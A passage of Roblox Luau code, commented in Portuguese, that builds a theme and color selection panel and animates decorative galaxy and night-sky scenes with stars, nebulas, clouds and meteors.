		ScrollingDirection = Enum.ScrollingDirection.Y, Active = true,
		ClipsDescendants = true, VerticalScrollBarInset = Enum.ScrollBarInset.Always,
	}, root)
	local layout = make("UIListLayout", {SortOrder = Enum.SortOrder.LayoutOrder}, list)
	make("UIPadding", {PaddingLeft = UDim.new(.012, 0), PaddingRight = UDim.new(.022, 0)}, list)

	local function grid(name, heading, order, isTheme)
		local header = label(list, heading, UDim2.new(), UDim2.new(), 12, rgb(186, 198, 226))
		header.Font = Enum.Font.GothamBold
		header.LayoutOrder = order
		local frame = make("Frame", {
			Name = name, BackgroundTransparency = 1, LayoutOrder = order + 1,
		}, list)
		local arrangement = make("UIGridLayout", {SortOrder = Enum.SortOrder.LayoutOrder}, frame)
		table.insert(grids, {frame = frame, header = header, layout = arrangement, themes = isTheme})
		return frame
	end

	local specials = grid("Especiais", "TEMAS ESPECIAIS", 1, true)
	local solidGrid = grid("Cores", "SOMENTE CORES", 3, false)
	local pastelGrid = grid("Pasteis", "CORES PASTÉIS", 5, false)

	local applyTheme, updateRenderer

	local function register(button, entry)
		local border = make("UIStroke", {Color = rgb(86, 107, 148), Thickness = 1, Transparency = 0.55}, button)
		local badge = make("Frame", {
			Name = "Selecionado", AnchorPoint = Vector2.new(1, 0), Position = UDim2.fromScale(.965, .06),
			Size = UDim2.fromScale(1, entry.effect and .22 or .33),
			BackgroundColor3 = rgb(22, 31, 49), BackgroundTransparency = 0.05, Visible = false, ZIndex = z + 3,
		}, button)
		make("UIAspectRatioConstraint", {AspectRatio = 1, DominantAxis = Enum.DominantAxis.Height}, badge)
		round(badge, 10)
		assetImage("check", badge, {Position = UDim2.fromScale(.15, .15), Size = UDim2.fromScale(.70, .70), ZIndex = z + 4})
		buttons[entry.id] = {button = button, border = border, badge = badge}
		connect(button.Activated, function() applyTheme(entry.id) end)
		connect(button.MouseEnter, function()
			if current ~= entry.id then border.Transparency = 0.12 end
		end)
		connect(button.MouseLeave, function()
			if current ~= entry.id then border.Transparency = 0.55 end
		end)
	end

	for index, entry in ipairs(themes) do
		local card = make("TextButton", {
			Name = entry.id, Text = "", BackgroundColor3 = white, AutoButtonColor = false,
			LayoutOrder = index, ClipsDescendants = true,
		}, specials)
		make("UICorner", {CornerRadius = UDim.new(.15, 0)}, card)
		make("UIGradient", {Color = entry.id == "namorados" and ColorSequence.new({ColorSequenceKeypoint.new(0,entry.a),ColorSequenceKeypoint.new(.55,rgb(145,15,85)),ColorSequenceKeypoint.new(1,entry.b)}) or ColorSequence.new(entry.a, entry.b), Rotation = 25}, card)
		assetImage(entry.icon, card, {
			Name = "ThemeIcon", Position = UDim2.fromScale(.055, .23), Size = UDim2.fromScale(.19, .54),
			ImageColor3 = entry.ink, ImageTransparency = .04, ZIndex = z + 1,
		})
		local name = label(card, entry.name, UDim2.fromScale(.295, .12), UDim2.fromScale(.55, .33), 16)
		name.Name = "Nome"
		name.Font = Enum.Font.GothamBold
		local detail = label(card, entry.detail, UDim2.fromScale(.295, .485), UDim2.fromScale(.67, .42), 11, rgb(235, 238, 251))
		detail.Name = "Descricao"
		register(card, entry)
	end

	for variant, parent in ipairs({solidGrid, pastelGrid}) do
		for index, entry in ipairs(colors) do
			local id = entry.id .. (variant == 2 and "-pastel" or "")
			local selected = catalog[id]
			local swatch = make("TextButton", {
				Name = id, Text = "", BackgroundColor3 = selected.a, AutoButtonColor = false, LayoutOrder = index,
			}, parent)
			make("UICorner", {CornerRadius = UDim.new(.18, 0)}, swatch)
			local caption = label(swatch, entry.name, UDim2.fromScale(.05, .52), UDim2.fromScale(.9, .39), 12,
				variant == 2 and rgb(37, 45, 64) or white)
			caption.TextXAlignment = Enum.TextXAlignment.Center
			register(swatch, selected)
		end
	end

	local function uiScale(target)
		local scale = 1
		local node = target or root
		while node do
			local modifier = node:FindFirstChildOfClass("UIScale")
			if modifier then scale *= modifier.Scale end
			node = node.Parent
		end
		return math.max(scale, 0.01)
	end

	local function resize()
		-- Medidas verticais em frações da janela visível. A lista usa o canvas como base.
		local width = list.AbsoluteSize.X
		if width <= 0 then return end
		local gap, headingHeight = .036, .087
		local total = 0
		for _, item in ipairs(grids) do
			local columns = item.themes and 2 or (width >= 255 and 5 or 3)
			local rows = math.ceil((item.themes and #themes or #colors) / columns)
			local height = item.themes and .315 or .225
			local gridHeight = rows * height + (rows - 1) * gap
			item.height = gridHeight
			total += headingHeight + gridHeight + gap * 2
			item.layout.FillDirectionMaxCells = columns
			item.layout.CellPadding = UDim2.fromScale(.022, gap / gridHeight)
			item.layout.CellSize = UDim2.fromScale((.995 - .022 * (columns - 1)) / columns, height / gridHeight)
		end
		-- CanvasSize.Scale é relativo ao pai da lista. As linhas usam a janela visível.
		list.CanvasSize = UDim2.fromScale(0, total * list.Size.Y.Scale)
		local compact = width < 280
		for _, entry in ipairs(themes) do
			local card = buttons[entry.id].button
			card.Descricao.Visible = not compact
			card.Nome.Position = UDim2.fromScale(.295, compact and .29 or .12)
			card.Nome.Size = UDim2.fromScale(.55, compact and .42 or .33)
		end
		layout.Padding = UDim.new(gap / total, 0)
		for _, item in ipairs(grids) do
			item.header.Size = UDim2.fromScale(1, headingHeight / total)
			item.frame.Size = UDim2.fromScale(1, item.height / total)
		end
	end
	connect(list:GetPropertyChangedSignal("AbsoluteSize"), resize)

	local function panelVisible()
		local node = mainFrame
		while node do
			if node:IsA("GuiObject") and not node.Visible then return false end
			if node:IsA("LayerCollector") and not node.Enabled then return false end
			node = node.Parent
		end
		return mainFrame.Parent ~= nil and mainFrame.AbsoluteSize.X > 0 and mainFrame.AbsoluteSize.Y > 0
	end

	local function gatherObstacles()
		table.clear(obstacles)
		local origin = mainFrame.AbsolutePosition
		local function visit(parent)
			for _, obj in ipairs(parent:GetChildren()) do
				local visualLayer = obj.Name == "HPXThemeEffects" or obj.Name == "HPXNightScene" or obj.Name == "HPXGalaxyScene"
				if obj:IsA("GuiObject") and obj.Visible and not visualLayer then
					local textContent = (obj:IsA("TextLabel") or obj:IsA("TextBox")) and obj.Text ~= ""
					local control = obj:IsA("GuiButton") or textContent
					local covers = obj.BackgroundTransparency < 0.95 or control
					local mainArea = math.max(mainFrame.AbsoluteSize.X * mainFrame.AbsoluteSize.Y, 1)
					local objectArea = obj.AbsoluteSize.X * obj.AbsoluteSize.Y
					-- Superficies grandes são fundos; seus botões e textos continuam bloqueando efeitos.
					local largeSurface = not control and objectArea > mainArea * 0.18
					if covers and not largeSurface then
						local p, s = obj.AbsolutePosition - origin, obj.AbsoluteSize
						table.insert(obstacles, {x = p.X, y = p.Y, w = s.X, h = s.Y})
					else
						visit(obj)
					end
				end
			end
		end
		visit(mainFrame)
	end

	local function smoothstep(t)
		t = math.clamp(t, 0, 1)
		return t * t * (3 - 2 * t)
	end

	local function exposure(x, y, size)
		local opacity = 1
		for _, rect in ipairs(obstacles) do
			local dx = math.max(rect.x - x, 0, x - rect.x - rect.w)
			local dy = math.max(rect.y - y, 0, y - rect.y - rect.h)
			local distance = math.sqrt(dx * dx + dy * dy)
			opacity = math.min(opacity, smoothstep((distance - size * 0.5) / math.max(8, size)))
			if opacity == 0 then break end
		end
		return opacity
	end

	local function openPoint(size)
		return random:NextNumber(0.05, 0.95), random:NextNumber(0.05, 0.95)
	end

	local romance = {}
	local function clearEffects()
		table.clear(romance)
		table.clear(particles)
		table.clear(bulbs)
		table.clear(bursts)
		table.clear(decorations)
		table.clear(nightStars)
		table.clear(nightClouds)
		table.clear(nightMeteors)
		table.clear(galaxyNebulas)
		table.clear(galaxyStars)
		table.clear(galaxyMeteors)
		galaxyBaseGradient = nil
		galaxyBorderGradient = nil
		if galaxyScene then
			galaxyScene:Destroy()
			galaxyScene = nil
		end
		if nightScene then
			nightScene:Destroy()
			nightScene = nil
			nightMoon = nil
			nightMoonGlow = nil
		end
		if effects then
			effects:Destroy()
			effects = nil
		end
		if border then
			border:Destroy()
			border = nil
		end
		if rim then
			rim:Destroy()
			rim = nil
			rimGradient = nil
		end
		if galaxyBorderGlow then
			galaxyBorderGlow:Destroy()
			galaxyBorderGlow = nil
		end
	end

	local function addDecoration(key, x, y, size, color, opacity, phase, sway)
		local object = assetImage(key, effects, {
			Name = "Ambient", ImageColor3 = color, ImageTransparency = 1,
			AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(x, y),
			Size = UDim2.fromOffset(size, size), ZIndex = 49,
		})
		local item = {
			kind = "ambient", object = object, x = x, y = y, size = size,
			opacity = opacity, phase = phase or random:NextNumber(0, math.pi * 2),
			sway = sway or 0.006, spin = random:NextNumber(-2.5, 2.5),
		}
		table.insert(decorations, item)
		return item
	end

	local function addLine(a, b, color, opacity, thickness, wire)
		local object = make("Frame", {
			Name = wire and "LightWire" or "Constellation", BackgroundColor3 = color,
			BackgroundTransparency = 1, AnchorPoint = Vector2.new(0.5, 0.5),
			Size = UDim2.fromOffset(1, thickness or 1), ZIndex = wire and 52 or 49,
		}, effects)
		table.insert(decorations, {
			kind = wire and "wire" or "line", object = object,
			a = a, b = b, opacity = opacity, thickness = thickness or 1,
		})
	end

	local function cartoonStar(shape, parent, color, properties)
		if shape == "dot" then
			properties.ImageColor3 = color
			return assetImage("dot", parent, properties), nil
		end
		local object = make("Frame", {
			Name = "CartoonStar", BackgroundTransparency = 1,
		}, parent)
		for property, value in pairs(properties) do
			if property == "ImageTransparency" then
				-- A transparência é aplicada nas pontas abaixo.
			else
				object[property] = value
			end
		end
		local parts = {}
		local function point(size, rotation)
			local part = make("Frame", {
				Name = "StarPoint", BackgroundColor3 = color, BackgroundTransparency = 1,
				AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
				Size = size, Rotation = rotation, ZIndex = properties.ZIndex or z,
			}, object)
			round(part, 99)
			table.insert(parts, part)
		end
		point(UDim2.new(0, shape == "sparkle" and 2.2 or 2.8, 1, -2), 0)
		point(UDim2.new(1, -2, 0, shape == "sparkle" and 2.2 or 2.8), 0)
		if shape == "star" then
			point(UDim2.new(0, 1.5, 1, 2), 45)
			point(UDim2.new(0, 1.5, 1, 2), -45)
		end
		local center = make("Frame", {
			Name = "StarCore", BackgroundColor3 = color, BackgroundTransparency = 1,
			AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(shape == "sparkle" and 3.5 or 4.5, shape == "sparkle" and 3.5 or 4.5),
			ZIndex = properties.ZIndex or z,
		}, object)
		round(center, 99)
		table.insert(parts, center)
		return object, parts
	end

	local function cartoonSnowflake(parent, color, properties, compact)
		local object = make("Frame", {Name = "Snowflake", BackgroundTransparency = 1}, parent)
		for property, value in pairs(properties) do object[property] = value end
		local parts = {}
		local function arm(length, thickness, x, y, rotation)
			local part = make("Frame", {
				Name = "SnowflakeArm", BackgroundColor3 = color, BackgroundTransparency = 1,
				AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(x, y),
				Size = UDim2.new(length, 0, 0, thickness), Rotation = rotation,
				ZIndex = properties.ZIndex or z,
			}, object)
			round(part, 10)
			table.insert(parts, part)
		end
		for axis = 0, 2 do arm(0.92, 1.35, 0.5, 0.5, axis * 60) end
		if not compact then
			for ray = 0, 5 do
				local angle = math.rad(ray * 60)
				local x = 0.5 + math.cos(angle) * 0.27
				local y = 0.5 + math.sin(angle) * 0.27
				arm(0.30, 1.05, x, y, ray * 60 + 45)
			end
		end
		return object, parts
	end

	local function cartoonGhost(parent, color, properties)
		local object = make("Frame", {Name = "CartoonGhost", BackgroundTransparency = 1}, parent)
		for property, value in pairs(properties) do object[property] = value end
		local bodyParts, faceParts = {}, {}
		local function shape(name, tint, x, y, width, height, radius, collection)
			local part = make("Frame", {
				Name = name, BackgroundColor3 = tint, BackgroundTransparency = 1,
				AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(x, y),
				Size = UDim2.fromScale(width, height), ZIndex = properties.ZIndex or z,
			}, object)
			round(part, radius)
			table.insert(collection, part)
			return part
		end
		shape("GhostHead", color, 0.5, 0.42, 0.72, 0.68, 999, bodyParts)
		shape("GhostBody", color, 0.5, 0.69, 0.72, 0.39, 8, bodyParts)
		for _, x in ipairs({0.20, 0.50, 0.80}) do
			shape("GhostHem", color, x, 0.84, 0.23, 0.23, 999, bodyParts)
		end
		local ink = rgb(51, 33, 76)
		shape("GhostEye", ink, 0.385, 0.47, 0.09, 0.13, 999, faceParts)
		shape("GhostEye", ink, 0.615, 0.47, 0.09, 0.13, 999, faceParts)
		shape("GhostMouth", ink, 0.50, 0.61, 0.07, 0.10, 999, faceParts)
		shape("GhostBlush", rgb(255, 157, 197), 0.31, 0.59, 0.10, 0.055, 999, faceParts)
		shape("GhostBlush", rgb(255, 157, 197), 0.69, 0.59, 0.10, 0.055, 999, faceParts)
		return object, bodyParts, faceParts
	end

	local function addGalaxyDetails()
		local midnight = rgb(16, 20, 61)
		local galacticBlue = rgb(37, 38, 107)
		local cosmicPurple = rgb(71, 37, 140)
		local magicViolet = rgb(120, 72, 199)
		local luminousLilac = rgb(181, 138, 255)
		local celestialBlue = rgb(101, 191, 255)
		local cottonPink = rgb(238, 153, 255)
		local starColors = {white, rgb(221, 235, 255), rgb(190, 171, 255), celestialBlue, luminousLilac}

		galaxyScene = make("Frame", {
			Name = "HPXGalaxyScene", BackgroundTransparency = 1, ClipsDescendants = true,
			Position = UDim2.fromScale(0, 0), Size = UDim2.fromScale(1, 1), ZIndex = 0,
		}, effects)
		galaxyScene:SetAttribute("HPXThemeOwned", true)

		local base = make("Frame", {
			Name = "GalaxyBase", BackgroundColor3 = midnight, BackgroundTransparency = 0,
			Position = UDim2.fromScale(0, 0), Size = UDim2.fromScale(1, 1), ZIndex = 0,
		}, galaxyScene)
		round(base, 14)
		galaxyBaseGradient = make("UIGradient", {
			Name = "GalaxyGradient", Rotation = 118,
			Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, midnight),
				ColorSequenceKeypoint.new(0.20, galacticBlue),
				ColorSequenceKeypoint.new(0.42, cosmicPurple),
				ColorSequenceKeypoint.new(0.63, magicViolet),
				ColorSequenceKeypoint.new(0.82, galacticBlue),
				ColorSequenceKeypoint.new(1, midnight),
			}),
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 0.04),
				NumberSequenceKeypoint.new(0.5, 0),
				NumberSequenceKeypoint.new(1, 0.06),
			}),
		}, base)

		local function addNebula(x, y, width, height, color, accent, rotation, phase)
			local outer = make("Frame", {
				Name = "GalaxyNebula", BackgroundColor3 = color, BackgroundTransparency = 0.86,
				AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(x, y),
				Size = UDim2.fromScale(width, height), Rotation = rotation, ZIndex = 0,
			}, galaxyScene)
			round(outer, 999)
			local gradient = make("UIGradient", {
				Color = ColorSequence.new(color, accent), Rotation = 0,
				Transparency = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 0.98),
					NumberSequenceKeypoint.new(0.24, 0.74),
					NumberSequenceKeypoint.new(0.52, 0.48),
					NumberSequenceKeypoint.new(0.76, 0.74),
					NumberSequenceKeypoint.new(1, 0.99),
				}),
			}, outer)
			local inner = make("Frame", {
				Name = "GalaxyNebulaCore", BackgroundColor3 = accent, BackgroundTransparency = 0.91,
				AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.52, 0.48),
				Size = UDim2.fromScale(0.72, 0.44), Rotation = -rotation * 0.45, ZIndex = 0,
			}, outer)
			round(inner, 999)
			make("UIGradient", {
				Color = ColorSequence.new(accent, color),
				Transparency = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 0.99), NumberSequenceKeypoint.new(0.5, 0.70),
					NumberSequenceKeypoint.new(1, 0.99),
				}), Rotation = 90,
			}, inner)
			table.insert(galaxyNebulas, {
				object = outer, inner = inner, gradient = gradient, x = x, y = y,
				width = width, height = height, rotation = rotation, phase = phase,
			})
		end

		-- Fitas suaves de nebulosa: são camadas achatadas para manter a leitura cartoon.
		addNebula(0.19, 0.24, 0.46, 0.18, magicViolet, luminousLilac, -18, 0.4)
		addNebula(0.78, 0.43, 0.42, 0.16, cosmicPurple, celestialBlue, 16, 1.8)
		addNebula(0.38, 0.78, 0.54, 0.18, galacticBlue, cottonPink, -12, 3.1)

		local function addStar(index)
			local depth = random:NextNumber(0, 1)
			local shapeRoll = random:NextNumber()
			local shape = shapeRoll < 0.68 and "sparkle" or shapeRoll < 0.84 and "star" or "dot"
			local size = shape == "dot" and (1.8 + depth * 1.3)
				or shape == "sparkle" and (6 + depth * 3.5)
				or (6.5 + depth * 3.5)
			local columns, rows = 6, 5
			local cell = index - 1
			local column, row = cell % columns, math.floor(cell / columns)
			local x = 0.055 + (column + random:NextNumber(0.16, 0.84)) * (0.89 / columns)
			local y = 0.065 + (row + random:NextNumber(0.18, 0.82)) * (0.87 / rows)
			local color = starColors[random:NextInteger(1, #starColors)]
			local object, starParts = cartoonStar(shape, effects, color, {
				Name = "GalaxyStar", ImageTransparency = 1,
				AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(x, y),
				Size = UDim2.fromOffset(size, size), Rotation = random:NextNumber(-20, 20), ZIndex = 50,
			})
			table.insert(galaxyStars, {
				object = object, x = x, y = y, size = size, depth = depth,
				phase = random:NextNumber(0, math.pi * 2), rate = random:NextNumber(0.16, 0.34),
				float = random:NextNumber(0.00025, 0.001), rotation = random:NextNumber(-18, 18),
				alpha = 0.48 + depth * 0.34, shape = shape, starParts = starParts,
			})
		end
		for index = 1, 30 do addStar(index) end

		local function addMeteor(index, color)
			local group = make("Frame", {
				Name = "GalaxyMeteor", BackgroundTransparency = 1, Size = UDim2.fromOffset(2, 2),
				Visible = false, ZIndex = 50,
			}, effects)
			local tail = make("Frame", {
				Name = "MeteorTail", BackgroundColor3 = color, BackgroundTransparency = 1,
				AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.fromOffset(-2, 0),
				Size = UDim2.fromOffset(86, 3), ZIndex = 49,
			}, group)
			round(tail, 3)
			make("UIGradient", {
				Color = ColorSequence.new(color:Lerp(white, 0.55), color),
				Transparency = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(0.48, 0.84),
					NumberSequenceKeypoint.new(0.82, 0.26), NumberSequenceKeypoint.new(1, 0),
				}),
			}, tail)
			local core = make("Frame", {
				Name = "MeteorCore", BackgroundColor3 = white, BackgroundTransparency = 1,
				AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.fromOffset(-2, 0),
				Size = UDim2.fromOffset(48, 1.2), ZIndex = 50,
			}, group)
			round(core, 2)
			make("UIGradient", {Color = ColorSequence.new(color, white), Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(0.76, 0.65), NumberSequenceKeypoint.new(1, 0),
			})}, core)
			local glow = make("Frame", {
				Name = "MeteorGlow", BackgroundColor3 = color, BackgroundTransparency = 1,
				AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromOffset(0, 0),
				Size = UDim2.fromOffset(22, 22), ZIndex = 49,
			}, group)
			round(glow, 999)
			local head, headParts = cartoonStar(index % 2 == 0 and "sparkle" or "star", group, white, {
				Name = "MeteorHead", ImageTransparency = 1,
				AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0, 0),
				Size = UDim2.fromOffset(index % 2 == 0 and 13 or 11, index % 2 == 0 and 13 or 11), ZIndex = 52,
			})
			local sparks = {}
			for sparkIndex = 1, 2 do
				local spark = assetImage("dot", group, {
					Name = "MeteorSpark", ImageColor3 = sparkIndex == 1 and luminousLilac or color,
					ImageTransparency = 1, AnchorPoint = Vector2.new(0.5, 0.5),
					Size = UDim2.fromOffset(1.6 + sparkIndex * 0.45, 1.6 + sparkIndex * 0.45), ZIndex = 50,
				})
				table.insert(sparks, spark)
			end
			table.insert(galaxyMeteors, {
				object = group, tail = tail, core = core, glow = glow, head = head, headParts = headParts, sparks = sparks,
				color = color, x = random:NextNumber(0.06, 0.58), y = random:NextNumber(0.07, 0.48),
				dx = random:NextNumber(0.22, 0.38), dy = random:NextNumber(0.12, 0.24),
				length = random:NextNumber(58, 96), phase = random:NextNumber(0, 8),
				duration = random:NextNumber(1.15, 1.85), cooldown = random:NextNumber(4.8, 8.5),
				angle = 0,
			})
		end
		addMeteor(1, celestialBlue)
		addMeteor(2, luminousLilac)
		addMeteor(3, cottonPink)
	end

	local function animateGalaxy()
		if not galaxyScene then return end
		if galaxyBaseGradient then
			galaxyBaseGradient.Rotation = 116 + math.sin(clock * 0.055) * 7
			galaxyBaseGradient.Offset = Vector2.new(math.sin(clock * 0.035) * 0.12, math.cos(clock * 0.042) * 0.08)
		end
		for _, nebula in ipairs(galaxyNebulas) do
			local driftX = math.sin(clock * 0.055 + nebula.phase) * 0.012
			local driftY = math.cos(clock * 0.045 + nebula.phase) * 0.008
			local pulse = (math.sin(clock * 0.22 + nebula.phase) + 1) * 0.5
			nebula.object.Position = UDim2.fromScale(nebula.x + driftX, nebula.y + driftY)
			nebula.object.Rotation = nebula.rotation + math.sin(clock * 0.08 + nebula.phase) * 1.6
			nebula.object.BackgroundTransparency = 0.88 - pulse * 0.025
			nebula.inner.BackgroundTransparency = 0.93 - pulse * 0.025
			nebula.gradient.Offset = Vector2.new(math.sin(clock * 0.12 + nebula.phase) * 0.08, 0)
		end
		for _, star in ipairs(galaxyStars) do
			local twinkle = (math.sin(clock * star.rate + star.phase) + 1) * 0.5
			-- Brilho respirando, sem ligar/desligar como pisca-pisca.
			local alpha = math.clamp(star.alpha * (0.97 + twinkle * 0.03), 0, 1)
			local driftX = math.sin(clock * 0.15 + star.phase) * star.float
			local driftY = math.cos(clock * 0.12 + star.phase) * star.float * 0.7
			local scale = 1 + twinkle * (star.shape == "dot" and 0.04 or 0.06)
			star.object.Position = UDim2.fromScale(star.x + driftX, star.y + driftY)
			star.object.Size = UDim2.fromOffset(star.size * scale, star.size * scale)
			star.object.Rotation = star.rotation
			if star.starParts then
				for _, part in ipairs(star.starParts) do
					part.BackgroundTransparency = 1 - alpha
				end
			else
				star.object.ImageTransparency = 1 - alpha
			end
			star.object.Visible = alpha > 0.01
		end
		for _, meteor in ipairs(galaxyMeteors) do
			local cycle = meteor.duration + meteor.cooldown
			local phase = (clock + meteor.phase) % cycle
			local active = phase < meteor.duration
			meteor.object.Visible = active
			if active then
				local t = phase / meteor.duration
				local travel = smoothstep(t)
				local alpha = smoothstep(math.min(t / 0.18, (1 - t) / 0.26, 1))
				local x = meteor.x + meteor.dx * travel
				local y = meteor.y + meteor.dy * travel
				meteor.angle = math.deg(math.atan2(meteor.dy, meteor.dx))
				meteor.object.Position = UDim2.fromScale(x, y)
				meteor.object.Rotation = meteor.angle
				meteor.tail.Size = UDim2.fromOffset(meteor.length * (0.72 + travel * 0.28), 2.2 + alpha * 1.2)
				meteor.core.Size = UDim2.fromOffset(meteor.length * 0.58, 1.1 + alpha * 0.8)
				meteor.tail.BackgroundTransparency = 1 - alpha * 0.72
				meteor.core.BackgroundTransparency = 1 - alpha * 0.84
				meteor.glow.BackgroundTransparency = 1 - alpha * 0.16
				meteor.glow.Size = UDim2.fromOffset(19 + alpha * 8, 19 + alpha * 8)
				if meteor.headParts then
					for _, part in ipairs(meteor.headParts) do
						part.BackgroundTransparency = 1 - alpha
					end
				else
					meteor.head.ImageTransparency = 1 - alpha
				end
				meteor.head.Size = UDim2.fromOffset(10 + alpha * 4, 10 + alpha * 4)
				for sparkIndex, spark in ipairs(meteor.sparks) do
					local sparkAlpha = alpha * (1 - (sparkIndex - 1) * 0.30) * (0.28 + math.sin(clock * 4 + sparkIndex) * 0.10)
					spark.Position = UDim2.fromOffset(-meteor.length * (0.26 + sparkIndex * 0.18), math.sin(clock * 3 + sparkIndex) * 0.8)
					spark.ImageTransparency = 1 - math.clamp(sparkAlpha, 0, 1)
					spark.Visible = sparkAlpha > 0.01
				end
			end
		end
	end

	local function addNightDetails()
		-- Cena fica presa ao painel completo e atrás dos controles.
		nightScene = make("Frame", {
			Name = "HPXNightScene", BackgroundTransparency = 1, ClipsDescendants = true,
			Position = UDim2.fromScale(0, 0), Size = UDim2.fromScale(1, 1), ZIndex = 0,
		}, mainFrame)
		nightScene:SetAttribute("HPXThemeOwned", true)

		local haze = make("Frame", {
			Name = "NightHaze", BackgroundColor3 = rgb(20, 32, 91), BackgroundTransparency = 0.64,
			Size = UDim2.fromScale(1, 1), ZIndex = 0,
		}, nightScene)
		make("UIGradient", {
			Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, rgb(9, 16, 53)),
				ColorSequenceKeypoint.new(0.48, rgb(44, 48, 125)),
				ColorSequenceKeypoint.new(1, rgb(28, 19, 78)),
			}),
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 0.48),
				NumberSequenceKeypoint.new(0.55, 0.82),
				NumberSequenceKeypoint.new(1, 0.34),
			}), Rotation = 90,
		}, haze)

		-- Lua pequena com halo em camadas, visível no quadro inteiro.
		local moonHalo = make("Frame", {
			Name = "NightMoonHalo", BackgroundColor3 = rgb(114, 186, 255), BackgroundTransparency = 0.91,
			AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.79, 0.19),
			Size = UDim2.fromOffset(100, 100), ZIndex = 1,
		}, nightScene)
		round(moonHalo, 999)
		nightMoonGlow = make("Frame", {
			Name = "NightMoonGlow", BackgroundColor3 = rgb(167, 215, 255), BackgroundTransparency = 0.88,
			AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.79, 0.19),
			Size = UDim2.fromOffset(66, 66), ZIndex = 1,
		}, nightScene)
		round(nightMoonGlow, 999)
		nightMoon = make("Frame", {
			Name = "NightMoon", BackgroundColor3 = rgb(232, 245, 255), BackgroundTransparency = 0.02,
			AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.79, 0.19),
			Size = UDim2.fromOffset(37, 37), ZIndex = 2,
		}, nightScene)
		round(nightMoon, 999)
		make("UIGradient", {Color = ColorSequence.new(white, rgb(170, 207, 255)), Rotation = 35}, nightMoon)
		local moonShine = make("Frame", {
			Name = "MoonShine", BackgroundColor3 = white, BackgroundTransparency = 0.48,
			AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.34, 0, 0.30, 0),
			Size = UDim2.fromOffset(8, 8), ZIndex = 3,
		}, nightMoon)
		round(moonShine, 999)

		-- Nuvens baixas e largas, sem contorno de balão.
		local cloudSpecs = {
			{0.10, 0.91, 0.36, 0.10, rgb(20, 42, 102), rgb(90, 160, 223), 0.2},
			{0.52, 0.96, 0.42, 0.12, rgb(16, 34, 87), rgb(80, 143, 210), 1.7},
			{0.91, 0.88, 0.30, 0.09, rgb(24, 43, 104), rgb(102, 163, 226), 3.4},
		}
		for _, spec in ipairs(cloudSpecs) do
			local cloud = make("Frame", {
				Name = "NightCloudBand", BackgroundColor3 = spec[5], BackgroundTransparency = 0.48,
				AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(spec[1], spec[2]),
				Size = UDim2.fromScale(spec[3], spec[4]), Rotation = -2, ZIndex = 1,
			}, nightScene)
			round(cloud, 999)
			make("UIGradient", {
				Color = ColorSequence.new(spec[5], spec[6]), Rotation = 90,
				Transparency = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 0.72), NumberSequenceKeypoint.new(0.52, 0.22),
					NumberSequenceKeypoint.new(1, 0.78),
				}),
			}, cloud)
			local lobe = make("Frame", {
				Name = "NightCloudLobe", BackgroundColor3 = spec[6], BackgroundTransparency = 0.78,
				AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.30, 0.20),
				Size = UDim2.fromScale(0.27, 0.70), ZIndex = 1,
			}, cloud)
			round(lobe, 999)
			table.insert(nightClouds, {object = cloud, lobe = lobe, x = spec[1], y = spec[2], phase = spec[7]})
		end

		local starColors = {
			white, rgb(198, 229, 255), rgb(160, 207, 255),
			rgb(204, 184, 255), rgb(255, 226, 174),
		}
		local function addNightStar(index)
			local x = random:NextNumber(0.035, 0.965)
			local y = random:NextNumber(0.045, 0.955)
			local size = random:NextNumber(5, 12)
			local color = starColors[random:NextInteger(1, #starColors)]
			local form = index % 4 == 0 and "star" or "sparkle"
			local object, parts = cartoonStar(form, nightScene, color, {
				Name = "NightStar", AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.fromScale(x, y), Size = UDim2.fromOffset(size, size),
				Rotation = random:NextNumber(-15, 15), ZIndex = 3,
			})
			local isDot = index % 5 == 0
			if isDot then
				object:Destroy()
				object = make("Frame", {
					Name = "NightStarPoint", BackgroundColor3 = color, BackgroundTransparency = 0.20,
					AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(x, y),
					Size = UDim2.fromOffset(random:NextNumber(2, 3.5), random:NextNumber(2, 3.5)), ZIndex = 3,
				}, nightScene)
				round(object, 999)
				parts = nil
			end
			table.insert(nightStars, {
				object = object, parts = parts, x = x, y = y, size = size,
				phase = random:NextNumber(0, math.pi * 2), rate = random:NextNumber(0.18, 0.42),
				alpha = random:NextNumber(0.46, 0.88), drift = random:NextNumber(0.0005, 0.0025),
			})
		end
		for index = 1, 52 do addNightStar(index) end

		local function makeMeteor(index, tint)
			local function bar(name, color, thickness, zIndex)
				local object = make("Frame", {
					Name = name, BackgroundColor3 = color, BackgroundTransparency = 1,
					AnchorPoint = Vector2.new(0.5, 0.5), Size = UDim2.fromOffset(1, thickness),
					ZIndex = zIndex, Visible = false,
				}, nightScene)
				round(object, math.max(1, math.floor(thickness * 0.5)))
				make("UIGradient", {
					Color = ColorSequence.new(tint, white),
					Transparency = NumberSequence.new({
